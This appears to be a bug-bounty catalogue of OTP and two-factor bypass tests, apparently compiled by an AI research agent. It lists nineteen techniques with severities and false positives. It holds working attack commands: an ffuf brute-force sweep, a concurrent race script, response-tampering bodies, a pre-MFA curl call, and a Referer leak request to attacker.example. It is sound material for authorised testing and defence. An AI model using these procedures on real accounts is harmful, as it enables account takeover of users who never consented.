# OTP / 2FA bypass catalogue

Every technique below is a *test procedure* an operator can run against an in-scope target, plus what the
broken implementation looks like, what severity it carries and how it gets rejected as a false positive.

## Provenance and the paywall problem (read this first)

The designated source, `infosecwriteups.com/the-ultimate-guide-to-otp-bypass-techniques-testing-methods-8d9dc19d06f9`
("OTP Bypass Techniques Every Bug Hunter Should Know", 𝙇𝙤𝙨𝙩𝙨𝙚𝙘, 5 Dec 2026), is a **Medium member-only story**.
I fetched it directly, plus `freedium.cfd`, `scribe.rip`, `readmedium.com`, `medium.rip`, `r.jina.ai`, the Medium
`?format=json` API and archive.org's availability API. The page body stops at the end of §1 and the start of §1's
"Parameter Tampering" subsection, behind `Create an account to read the full story`. No archive snapshot exists
(`archived_snapshots: {}`), the freedium domain is now parked ("This domain may be for sale"), readmedium returns
403, scribe.rip returns 404, and archive.org has never captured the URL. **Sections 2..N of that article are not
recoverable and are marked as such here; I have not invented their contents.**

So this catalogue is built from three in-batch sources, each tagged per technique:

| Tag | Source | What it contributes |
|---|---|---|
| `[IW]` | The paywalled InfoSec Write-ups article (visible portion only) | The response-manipulation procedure, exact JSON request/response shapes, the two-account response-harvesting method |
| `[CBH]` | `elementalsouls/Claude-BugHunter` → `skills/hunt-mfa-bypass/SKILL.md` (MIT/CC BY 4.0) | Seven named MFA patterns, the prefix-oracle technique, race parameters (30 concurrent, not 2), severity reasoning for chains |
| `[BBT]` | `bugbountytips.org` tip pages (linked individually, Dec 2026) | OTP brute-force confirmation method, reset-code-in-response, Referer token leak, reset-by-account-ID IDOR, MFA fallback field removal, captcha-token replay |

Where a technique the brief listed (e.g. "OTP reuse", "cross-account OTP") is **not** covered by the visible part of
`[IW]`, it is covered by `[CBH]` or `[BBT]` and says so. Nothing here is inferred from the title of a section I could
not read.

---

## How OTP flows actually break (the model that makes the catalogue usable)

An OTP flow has five places a server can fail, and every technique below is one of them:

1. **Issuance** — the code is too short, never expires, or is echoed back to the caller (`[BBT]` reset-code-in-response).
2. **Storage/state** — the code is kept after use, or in a session that is not bound to the code (`[CBH]` P2, P7).
3. **Verification** — the comparison is skipped, client-side, partial (`startsWith`), or fail-open on missing input
   (`[CBH]` P3/P4, `[BBT]` field removal).
4. **Transition** — the "verified" state is a flag the client can set, or a route gate placed one endpoint too late
   (`[IW]` §1, `[CBH]` P1/P4).
5. **Throttling** — no attempt counter, or the counter is per-IP while the identifier is per-phone (`[CBH]` P1,
   `[BBT]` brute-force tip).

Find the flow in Burp, enumerate those five slots, and test the slot rather than the screen.

---

## 1. Response manipulation — replace the failure body with the success body `[IW]`

**How to test (this is the article's own procedure, verbatim in structure):**

1. Register test account A on phone number A and request an OTP.
2. Enter an **incorrect** OTP for A and capture the failure response in the proxy.
3. Register test account B on a different phone number and request an OTP for B; enter the **correct** OTP and
   capture that success response. B gives you the exact success shape to impersonate.
4. Go back to account A, start verification again, intercept the response, and substitute B's success body for A's
   failure body, keeping A's identifiers:

   ```
   Original (A, wrong code)
   {"status":"verification_failed","phone_number":"+1-202-555-0148","account_ref":"USR-73192"}

   Modified (A, same identifiers, B's status)
   {"status":"verification_success","phone_number":"+1-202-555-0148","account_ref":"USR-73192"}
   ```
5. Forward the modified response and check whether A becomes verified **from the server's point of view** — request a
   protected resource or read `/users/me` with A's session, do not judge by the screen.

**Parameter tampering variant** `[IW]` — when the body is flat, flip individual values instead of the whole body:
`"success": false → true`, `"verified": false → true`, `"otp_valid": 0 → 1`.

**Vulnerable implementation:** the verification verdict is consumed by the client only — the SPA reads
`resp.status === "verification_success"` and then calls a "complete registration" endpoint that trusts a
client-supplied `verified: true`, or the session flag is set in localStorage/JWT payload the client writes.

**Severity / reportability:** Critical **only if** the server-side state changes (a session is upgraded or the
account is activated without a valid code). If the app merely shows the dashboard and every real API call still
returns 401, it is a UI bug, not an auth bypass — see §2 for the discriminating test.

**False positives:** apps that render optimistically and then re-check on the next request; response bodies that are
cached from the wrong account because you forgot to swap the session cookie; SPA route transitions that show the
next page but whose writes fail.

## 2. Status-code and flag tampering (the 401→200 variant) `[IW]`+`[CBH]`

**How to test:** same harvest as §1, but tamper the status line and the single boolean:

```
Original:   HTTP/1.1 401 Unauthorized   {"success":false,"message":"Invalid OTP"}
Modified:   HTTP/1.1 200 OK             {"success":true,"message":"Invalid OTP"}
```

Then, still with the tampered response, ask the **server** for post-authentication state:
`GET /api/me`, `GET /api/v1/sessions`, `POST /api/onboarding/complete`. A single 200 on a read that returns the
victim's data is proof; the tampered 200 itself is not.

`[CBH]` Pattern 3 states the same test as: submit `000000` or `123456`, and if the response is 200 **or returns a
session token**, validation is broken or client-side only.

**Vulnerable implementation:** verification is done in the browser (a JS comparison, or a "verified" route guard), and
the API has no server-side notion of "this session completed MFA".

**Severity:** Critical when the token/protected data actually arrives; High when it only unlocks a UI-only feature.

**False positives:** a 200 with `{"success":false}` still in the body (you changed only the status line — read the body);
a session token that is pre-MFA scoped and rejected by every privileged endpoint.

## 3. Client-side flow completion — skip the verify call entirely `[CBH]` P1 / `[IW]` step 7

**How to test:** walk the flow once, note every call it makes (`request-otp` → `verify-otp` → `activate`), then
replay only the **last** call with the pre-verification session, or navigate directly to the post-MFA route:

```
POST /api/v1/auth/verify-otp   -> drop this request entirely
POST /api/v1/auth/activate     -> send with the session cookie issued after the password step
GET  /dashboard                -> or simply request this with the pre-MFA cookie
```

**Vulnerable implementation:** middleware gates `/mfa` instead of gating everything that requires MFA, so the
post-MFA state is reachable from the pre-MFA session; or `activate` accepts any authenticated session without
checking an `mfa_completed` claim.

**Severity:** Critical — this is the cheapest ATO path and needs no guessing.

**False positives:** an `activate` that returns `mfa_required: true` and creates nothing; a `/dashboard` shell that
renders but whose data calls 403.

## 4. OTP not invalidated after successful use (replay) `[CBH]` P2

**How to test:**

1. Complete a valid MFA flow with a code you own; note the code.
2. Log out, log in again with the same credentials so a **new** challenge is issued.
3. Submit the **old** code for the new challenge.

**Vulnerable implementation:** the code row is never marked consumed, or the "used" flag is set on the session rather
than the code, so a second session can reuse it. Related: verifying does not delete sibling codes issued earlier.

**Severity:** High (not Critical) — it needs the attacker to have observed one valid code (shoulder-surf, SMS
interception, a log, or a leaked response). `[CBH]` rates it "persistent session hijack = High"; escalate to Critical
only when combined with a way to obtain the first code.

**False positives:** TOTP (RFC 6238) is *time-windowed by design* — the same 6 digits legitimately work for the rest
of the 30s window and across a ±1 step drift. Replay only counts if the code still works **after** a new challenge
was issued or after the window has closed. Always test with a *pushed* OTP (SMS/email), not a rolling TOTP.

## 5. Prefix / incremental validation oracle `[CBH]` P4

**How to test (do the whole sweep in ONE session — re-logging in regenerates the code and throws away progress):**

1. Submit a 1–3 digit value in the **body** (`{"otp":"1"}`), not the query string, or the server reads empty.
2. Compare a correct prefix against a wrong prefix: different message, different length, different status, or a
   measurable timing delta means the validator leaks correctness per chunk.
3. Walk it: keep the prefix that "responds correct", append `0..9`, repeat. A 6-digit code falls in ≤60 requests
   instead of 10⁶.
4. Also sweep `otp=0..9` first — some apps award success on *any* correct prefix, so a correct first digit is a win.

**Vulnerable implementation:** `if (storedCode.startsWith(userInput)) return success;` or per-digit comparison that
short-circuits with distinguishable errors.

**Severity:** Critical (it is a full bypass with ≤60 requests).

**False positives:** length validation erroring differently for 1-digit vs 6-digit input (a format error, not an
oracle) — always compare *same-length* wrong codes against each other to establish the baseline.

## 6. No rate limit — brute force the 10⁶ space `[CBH]` P1, `[BBT]`

**How to test** `[BBT]` (the article-style confirmation is better than firing 10⁶ requests blind):

1. Trigger the send endpoint for a number you control and note the verification handle it returns (`api_id`,
   `request_id`, `challenge_token`).
2. Submit verification repeatedly **with that same handle** and a different six-digit code each time.
3. If you keep getting `200` with no `429`, no CAPTCHA, and no lockout after ~50 requests, the endpoint accepts the
   whole million-value space.
4. Confirm the bug rather than assuming it: a wrong code must produce a *distinguishable* failure and the correct one
   an authenticated session — otherwise you have only proven "the endpoint answers".

`[CBH]` gives the ffuf harness (stop at the point of proof; the full 10⁶ sweep is not required and is not polite):

```bash
ffuf -u https://target/api/verify-otp -X POST \
  -H 'Content-Type: application/json' -H 'Cookie: session=YOUR_SESSION' \
  -d '{"otp":"FUZZ"}' -w <(seq -w 000000 999999) -fc 400,429 -t 5
```

**Vulnerable implementation:** the attempt counter is per-IP (rotate/absent), or incremented **after** the compare,
or reset by requesting a new OTP while the old one stays valid.

**Severity:** the capability is Critical (ATO), but most programs will pay High/Medium for "missing rate limit" alone
and want the demonstrated takeover. Submit with the smallest proof: N wrong attempts without throttle **plus** one
correct one landing you in the account. `[CBH]` warns: rate-limit-only findings are on the always-rejected list
unless chained.

**False positives:** a 200 that is `{"valid":false}`; a soft lockout that triggers at attempt 51 (you stopped at 50);
per-account throttling that a different target identifier resets (that is a real bypass — say so).

## 7. OTP / reset code leaked in the response or the UI `[BBT]`

**How to test:** submit your **own** email or phone to the forgot-password form and read the response body, the HTML,
and any "show code"/"view code" affordance instead of the inbox.

`Z8C5DEYF4NAP` — "Check whether the password reset code is returned in the response or UI": look in JSON
(`{"code":"482913"}`, `debug_otp`, `otp_hint`), in a popup, or behind a link. Then use it to set a new password and
prove takeover. While there, compare an unregistered identifier's response to a registered one — a different message
is user enumeration (report separately, usually Informational→Low).

**Vulnerable implementation:** a debug/dev branch shipped to prod, a "return the code for QA" query flag
(`?debug=1`), or the code rendered into the page for "convenience" for the requester.

**Severity:** Critical (zero-knowledge ATO) when the victim's identifier alone is enough to fetch their code.

**False positives:** the code you see is *your own* code for *your own* account (that is the feature working);
response contains a masked hint (`***-**91`) rather than the code.

## 8. Reset-token leak through the Referer header `[BBT]`

**How to test:** request a reset for your own account, open the emailed link (`/reset?token=…`), and watch every
cross-origin request the reset page makes — analytics, fonts, pixels, scripts. Any of them carrying
`Referer: https://target/reset-password?token=…` hands the token to a third party. Confirm by standing up your own
endpoint and observing the token arrive:

```
GET /pixel.gif HTTP/1.1
Host: attacker.example
Referer: https://target.com/reset-password?token=RESET_TOKEN
```

**Vulnerable implementation:** no `Referrer-Policy: no-referrer` / `same-origin` on the token-bearing page, and the
token lives in the query string.

**Severity:** Medium–High. It is only Critical if you can show a *third party that the target controls or trusts
receiving it* (e.g. a support-chat widget that logs referrers), because you otherwise need to host the pixel.

**False positives:** tokens single-use and already consumed; referrer truncated by the browser's default policy; a
token that is bound to the requesting session and useless to the third party.

## 9. Race condition on verification (TOCTOU) `[CBH]` P5

**How to test:** fire ~30 concurrent submissions of the **same** code for the same challenge, over HTTP/2 single-packet
where possible (Turbo Intruder / `asyncio.gather`). Two requests are not enough — they serialise and both come back
"already used", which reads as a false negative.

```python
async def race():                     # [CBH] Pattern 5, 30 streams
    async with aiohttp.ClientSession(cookies={"session": S}) as s:
        r = await asyncio.gather(*[s.post("https://target/api/mfa/verify", json={"otp": "123456"}) for _ in range(30)])
```

Race confirmed if **more than one** success comes back, or one success among many "already-used" responses.

**What it is actually for:** not "guess twice" — it is the primitive that turns *one* observed code into N verified
sessions, or that lets two sibling actions (binding an email, issuing a session) both pass a check meant to allow one.

**Severity:** High; Critical when the duplicated action is a password change or a session mint.

**False positives:** idempotent success responses (the same session token returned twice is fine, not a bug); a load
balancer replaying the response; the app accepting 1 of 30 and returning "invalid" for the rest (that is correct).

## 10. MFA-step skip via the pre-MFA session `[CBH]` P1 / workflow

Distinct from §3 in target: here you are not skipping the *call*, you are testing whether the **post-MFA route is
gated at all**.

**How to test:** after the password step, capture the cookie the server sets (often named `pre_mfa`, `stage=1`, or a
JWT with `amr:["pwd"]`), then request `/dashboard`, `/api/me`, `/account/profile` with it:

```bash
curl -s -b "session=PRE_MFA_SESSION" https://target/dashboard
```

Any user data returned means MFA is enforced in the UI/route layer only.

**Severity:** Critical (ATO from password-only state).
**False positives:** the shell renders server-side but every data call 401s; a "pre-MFA" session that is genuinely
read-only for one restricted screen (name your scope honestly).

## 11. Cross-account / IDOR on the verification step (including reset-by-account-ID) `[BBT]`

**How to test** (`YP11RR4M1P46`, "Test password reset by account ID for IDOR and client-side OTP checks"):

1. Create your account, note your numeric account id.
2. Use the reset flow that takes an **account id** rather than an email, and increment/decrement it.
3. If the response becomes another user's reset flow (their masked email, their code prompt), the lookup is an IDOR —
   you can start a reset for any user.
4. At the code step, submit a wrong code and intercept the JSON; if a `"success"` flag is present, flip it and see
   whether the new-password form accepts you.

**Other cross-account shapes to try:** sending `{"challenge_id": <victim's>, "otp": <yours>}` (does verification bind
the code to the identifier it was issued for?); verifying account A's code against account B's session; and asking the
verify response whether it echoes a `user_id` you can swap.

**Vulnerable implementation:** the challenge is keyed by `challenge_id` alone with no binding to the identifier/account
it was issued to; or the verify handler loads the account from the request body instead of from the session.

**Severity:** Critical when it completes an ATO; High when it only discloses a masked email.

**False positives:** generic errors for unknown ids (good); a challenge id that is bound but you reused your own.

## 12. MFA fallback fail-open — delete the answer fields `[BBT]`

**How to test** (`ZRQM66083EKR`, "Test MFA fallback by removing the answer fields"): when a backup second factor exists
(security questions), submit the form with the answer parameters **removed entirely** rather than wrong. Then try empty
strings, duplicated fields (`answer=1&answer=1`), and extra fields.

**Vulnerable implementation:** the check loops over *the answers the client sent* instead of over *the questions the
server issued*, so an empty set has nothing to contradict and the loop passes; or
`answers.every(a => a.correct)` on `[]` returns `true`.

**Severity:** Critical (no-knowledge bypass of the fallback → ATO).
**False positives:** the server returns "answers required" but the UI proceeds (again: verify server-side); fallback
disabled entirely (then it is not a bypass, it is good design).

## 13. Recovery / backup code weaknesses `[CBH]` P6

**How to test:** read the format from the UI and from the download file. 8 alphanumeric chars = 36⁸ ≈ 2.8T
(infeasible); 6–8 **digits** = 10⁶–10⁸ (feasible with no rate limit). Then: are codes reusable after exhaustion? Do
they regenerate predictably (sequential, timestamp-based)? Does `/api/me` return the `backup_codes` array in plaintext?

**Severity:** High alone; Critical when `/api/me` (or any read-IDOR) dumps them, since that is a clean ATO chain.
**False positives:** codes are 8+ chars from a 36-char alphabet and single-use — that is a correct implementation.

## 14. "Remember this device" trust escalation `[CBH]` P7

**How to test:** complete MFA once on device A, capture the `remember_device` / `trusted_token` cookie, then present it
from a different IP and a different User-Agent. If MFA is skipped, the trust is not bound to the device.

**Severity:** High (persistent ATO primitive once a cookie is stolen, e.g. via XSS).
**False positives:** the device token is bound to a fingerprint+IP and correctly rejected; the cookie only shortens the
challenge interval by design.

## 15. Anti-automation control reuse (CAPTCHA / challenge token replay) `[BBT]`

**How to test** (`2WRYQDPAG8EP`): solve a CAPTCHA in session A, capture the solved token, then submit it from session B
against the OTP endpoint. Also check whether the challenge response replays the last login attempt (a plaintext email
or password in the JSON confirms a credential leak, which is its own finding).

**Why it belongs in an OTP catalogue:** the CAPTCHA is the only thing between the attacker and §6. A replayable token
means §6 is back on the table even with a CAPTCHA in front.

**Severity:** Medium alone ("missing rate limit" family), Critical when chained with §6 to a takeover.
**False positives:** a token that is single-use per challenge and per session (correct); a token that expires in 60s
after solving.

## 16. Bypassing OTP entirely: unauthenticated token mint / impersonation endpoint `[BBT]`

**How to test** (`XXK7PRBZXMQZ`): grep the SPA bundle for endpoints that mint a token or return a profile by email —
`/impersonate`, `/act-as`, `/api/token?email=`, `/sso/callback` with no state. Request one for an address you know is
an employee **with no session cookie**. A JWT instead of 401 is a password-less login; set it as the session and
confirm the app treats you as that user, with SSO and MFA never running.

**Severity:** Critical.
**False positives:** the endpoint mints a *limited* token that the API rejects (test a privileged call); a token for
your own account echoed back by an authenticated endpoint.

## 17. OTP sent to a boundary the attacker controls (identifier tampering) `[CBH]` chain / `[BBT]` enumeration

**How to test:** after the code is issued to phone A, change the target identifier in the verify call
(`{"phone":"+1...A","code":"..."} → {"phone":"+1...attacker"}`), or add an alias field (`email`, `phone_alt`,
`whatsapp`) the server prefers. If the code issued for A is validated against the attacker's identifier, the attacker
receives the victim's code by redirecting delivery.

**Severity:** Critical when a second identifier field redirects delivery.
**False positives:** the server rejects any identifier that does not match the challenge (correct); the extra field is
ignored (also correct — say so, it is not a finding).

## 18. Session/verification state in the JWT claim `[CBH]`

**How to test:** decode the token after the password step and after MFA. If MFA is expressed as a claim
(`mfa:false`, `amr:["pwd"]`, `stage:1`), and the token is an `alg:none`/weak-HMAC/uploaded-key candidate (or the API
accepts the same claims in a cookie it does not sign), forge `mfa:true`. Also test whether the **pre-MFA** token is
accepted by the privileged API with the claim stripped.

**Severity:** Critical when the signature is forgeable; High when only a client-side check reads the claim.
**False positives:** RS256 with the key not exposed (no finding — do not claim JWT alg confusion without a forged token
that the server accepts).

## 19. Timing / message-difference oracles on verification

**How to test:** send the same-length wrong code 50× and record status, body length and latency; then send the correct
code and compare. A statistically distinct response for "valid prefix/wrong suffix" moves you to §5. A distinct
response for "code expired" vs "code wrong" is not a bypass but *is* useful for §6 sizing.

**Severity:** informational alone; it is the diagnostic that tells you which of the above to pursue.
**False positives:** noise; do not report timing without ≥50 samples and a stable baseline.

---

## Chain map — what each primitive is worth

`[CBH]`'s own severity reasoning, kept because it is the part triagers argue about:

| Primitive | Chain outcome | Severity |
|---|---|---|
| Response manipulation / param tampering that changes server state | client-side-only check | Critical |
| MFA step skip via pre-MFA session | auth-flow bypass | Critical |
| Prefix oracle (≤60 requests) | code recovery | Critical |
| No rate limit **+** a proven correct guess | ATO | Critical |
| OTP reuse after a new challenge | persistent session hijack | High |
| "Remember device" not bound to IP/UA | ATO primitive from cookie theft | High |
| Missing rate limit alone (`[CBH]`'s triage note) | rate-limit-only | usually rejected |
| Recovery codes dumped by `/api/me` | read-IDOR + XSS → ATO | Critical when chained |

`[CBH]`'s `triage-validation` note is worth repeating: *"Standalone MFA bypass is High; chained-with-password-oracle is
Critical; chained-with-cookie-theft-only is Critical. The chain question separates the two."*

## Evidence discipline for OTP reports

- Prove the **server** moved state: a subsequent authenticated read, not the tampered 200 and not the UI.
- Two accounts, always: one to harvest the success shape, one to be bypassed. Screenshot both IDs.
- One correct code only. Never sweep 10⁶ codes to "prove" a missing rate limit — 50 attempts plus one success is the
  report; the full sweep is a DoS and (per the workspace playbook) a rules violation.
- Never re-request an OTP mid-sweep (§5): the new code invalidates your prefix progress and can also reset the
  attempt counter you were measuring.
- State the flow stage you broke (issuance / storage / verification / transition / throttling) in the title; it is what
  makes a triager read past "OTP bypass" for the twentieth time.

## Gaps in this source set (stated, not papered over)

- The `[IW]` article's §2 onward (the bulk of its technique list) is paywalled and unrecoverable; anything it covered
  beyond response manipulation is represented here only if `[CBH]` or `[BBT]` independently documents it.
- Neither source documents **email-header/SMS-gateway injection** (OTP delivered with attacker-controlled `To:`), nor
  **SMPP/SS7 abuse** — both are real OTP classes with no in-batch support, so they are omitted rather than invented.
- No source here covers **TOTP seed leakage** (otpauth:// URI in a QR response) — a common and payable class; flagged
  as a gap for the next batch.
